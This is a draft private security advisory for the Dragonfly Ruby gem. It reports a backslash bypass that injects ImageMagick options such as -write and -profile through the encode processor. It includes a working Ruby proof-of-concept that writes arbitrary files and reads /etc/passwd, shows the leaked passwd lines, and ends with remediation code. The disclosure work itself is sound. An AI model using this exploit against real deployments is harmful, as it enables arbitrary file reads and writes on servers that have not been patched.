# DF-2026-01 — ImageMagick argument injection in `encode` processor (arbitrary file read/write)

> **CONFIDENTIAL — do not commit to a public branch, PR, issue or gist.** Submit through GitHub private vulnerability reporting (Security tab → “Report a vulnerability”) or e-mail the maintainer.

## Form fields (GitHub advisory)

| Field | Value |
|---|---|
| **Title** | ImageMagick argument injection in `encode` processor (arbitrary file read/write) |
| **CVE ID** | *(leave blank — request via maintainer/GitHub CNA)* |
| **Ecosystem / package** | RubyGems / `dragonfly` |
| **Affected versions** | `>= 1.4.0, <= 1.4.2` (also `master` @ `a740a9d`) |
| **Patched versions** | *none at the time of writing* |
| **Severity** | Critical — `CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` (9.1) |
| **CWE** | CWE-88 — Improper Neutralization of Argument Delimiters in a Command |
| **Reporter** | *[your name / handle]* |

---

## Summary

The `encode` processor restricts ImageMagick arguments to `-quality` using a regex over the raw argument string:

```ruby
WHITELISTED_ARGS = %w(quality)
IS_IN_WHITELISTED_ARGS = ->(args_string) {
  args_string.scan(/-\w+/).all? { |arg| WHITELISTED_ARGS.include?(arg.sub("-", "")) }
}
```

The regex requires a word character immediately after `-`. An argument such as `-\write /tmp/x` has a backslash there and is not matched. The string is then re-tokenised by `Shellwords.shellsplit`, which removes the backslash, so ImageMagick receives `-write`:

```ruby
# lib/dragonfly/image_magick/commands.rb
"#{convert_command} #{input_args} #{delegate_string}#{old_path}#{frame_string} #{args} #{new_path}"

# lib/dragonfly/shell.rb
args.shellsplit.map { |arg| escape(arg) }.join(' ')
```

The same technique injects `-profile`, `-resize`, `-define`, and any other ImageMagick option.

## Impact

An attacker who controls the `args` parameter of an `encode` step can:

* **Read arbitrary files** readable by the application user. `-\profile /etc/passwd` embeds the file in the served PNG's `zTXt` profile; the attacker downloads the image and extracts it. Confirmed with `/etc/passwd` in an HTTP **200** response.
* **Write/overwrite arbitrary files** writable by the application user with `-\write <path>`. Confirmed file creation.
* Inject resource-exhaustion options (availability).

On ImageMagick builds that permit `|` or delegate execution, this argument-injection class can escalate to command execution (the same class as CVE-2021-33473 / CVE-2021-33564); this was not demonstrated on the tested builds (IM 6.9.11-60, 7.1.2-18).

## Affected code (master `a740a9d`)

* `lib/dragonfly/image_magick/processors/encode.rb:9-24`
* `lib/dragonfly/image_magick/commands.rb:6-16`
* `lib/dragonfly/shell.rb:10-22`

## Why the existing fix does not cover it

1.4.0 removed the `convert` processor/generator and added `ParamValidators` after CVE-2021-33473/CVE-2021-33564. The `encode` validator was added specifically to reject `-write` (see `spec/dragonfly/image_magick/processors/encode_spec.rb`, “disallows bad args”). The backslash bypass passes that unit test while still delivering the option to ImageMagick.

## Preconditions

* The attacker controls the `args` parameter of an `encode` step:
  * a URL job served with `verify_urls false` (`process/encode` is not restricted by the fetch whitelists), **or**
  * an application that calls `image.encode(format, params[...])` and exposes the resulting URL.
* ImageMagick plugin enabled (`plugin :imagemagick`).

## Tested environment

```
Ubuntu 26.04.1 LTS (WSL2)
Ruby 3.3.8 (x86_64-linux)
Rack 3.2.9
ImageMagick 7.1.2-18 Q16
Dragonfly master a740a9d / v1.4.2
```

## Reproduction

### 1. Run the PoC

Save as `df01.rb` in the root of a Dragonfly checkout (so `lib/` resolves), then run `ruby df01.rb`.

```ruby
$LOAD_PATH.unshift File.expand_path('lib', __dir__)
require 'dragonfly'
require 'rack/mock'
require 'zlib'
require 'tmpdir'

root = Dir.mktmpdir('dfly-df01')
Dragonfly.app.configure do
  datastore :file, :root_path => File.join(root, 'store')
  url_format '/media/:job'
  verify_urls false
  secret 'x'
  plugin :imagemagick
end
app = Dragonfly.app
app.server.url_format = '/media/:job'
app.server.verify_urls = false

def extract_ztxt(png)
  out = []
  i = 8
  while i < png.bytesize
    len  = png[i, 4].unpack1('N')
    type = png[i + 4, 4]
    data = png[i + 8, len]
    if type == 'zTXt'
      nul = data.index("\x00")
      out << Zlib::Inflate.inflate(data[nul + 2..-1])
    end
    i += 12 + len
  end
  out
end

# --- write proof ---
job = app.new_job
job.steps << Dragonfly::Job::Generate.new(job, 'plain', '20', '20')
job.steps << Dragonfly::Job::Process.new(job, 'encode', 'png', '-\\write /tmp/dfly-write-proof.png')
r = Rack::MockRequest.new(app.server).get("/media/#{job.serialize}")
puts "write status=#{r.status} exists=#{File.exist?('/tmp/dfly-write-proof.png')} size=#{File.size('/tmp/dfly-write-proof.png') rescue nil}"

# --- read proof ---
job2 = app.new_job
job2.steps << Dragonfly::Job::Generate.new(job2, 'plain', '20', '20')
job2.steps << Dragonfly::Job::Process.new(job2, 'encode', 'png', '-\\profile /etc/passwd')
r2 = Rack::MockRequest.new(app.server).get("/media/#{job2.serialize}")
profile = extract_ztxt(r2.body).first.to_s
raw = [profile.gsub(/\s+/, '')].pack('H*') rescue ''
puts "read status=#{r2.status}"
puts raw.lines.grep(/root:/).first(1)
```

### 2. Expected vs observed

| Request | Expected secure behaviour | Observed |
|---|---|---|
| `-write /tmp/x` (no backslash) | Rejected (`InvalidParameter` / 500) | 500, no file — control |
| `-\write /tmp/x` | Rejected | **200**, file created (299-byte PNG) |
| `-\resize 7x3!` | Rejected | **200**, served image is 7×3 |
| `-\profile /etc/passwd` | Rejected | **200**, PNG `zTXt` profile contains `/etc/passwd` (3402 bytes) |

Observed output:

```
write status=200 exists=true size=299
read status=200
root:x:0:0:root:/root:/bin/bash
```

The profile is an 8BIM-style hex dump; after whitespace removal and hex decoding it contains:

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
...
```

## Remediation

1. **Primary:** stop building shell strings. Change `Commands.convert`/`generate` to build an argv array and call `Open3.capture3(*argv)` (the approach from the unmerged 2018 PR #490).
2. If the string interface must remain, validate the **post-`shellsplit` tokens**, not the raw string, and reject backslashes, quotes and whitespace in `args`.
3. Enforce a strict grammar, e.g. `\A(-quality\s+\d+\s*)*\z`, and expose quality as a typed parameter.
4. Defence in depth: run ImageMagick with a restrictive `policy.xml` (no delegates, no `@`, no `|`) under an unprivileged user.

Minimal band-aid for 1.4.x:

```ruby
IS_IN_WHITELISTED_ARGS = ->(args_string) {
  return false if args_string.nil?
  return true if args_string.empty?
  return false if args_string.include?("\\")
  tokens = Shellwords.shellsplit(args_string)
  tokens.each_slice(2).all? { |flag, value|
    flag == "-quality" && value.to_s.match?(/\A\d+\z/)
  }
rescue ArgumentError
  false
}
```
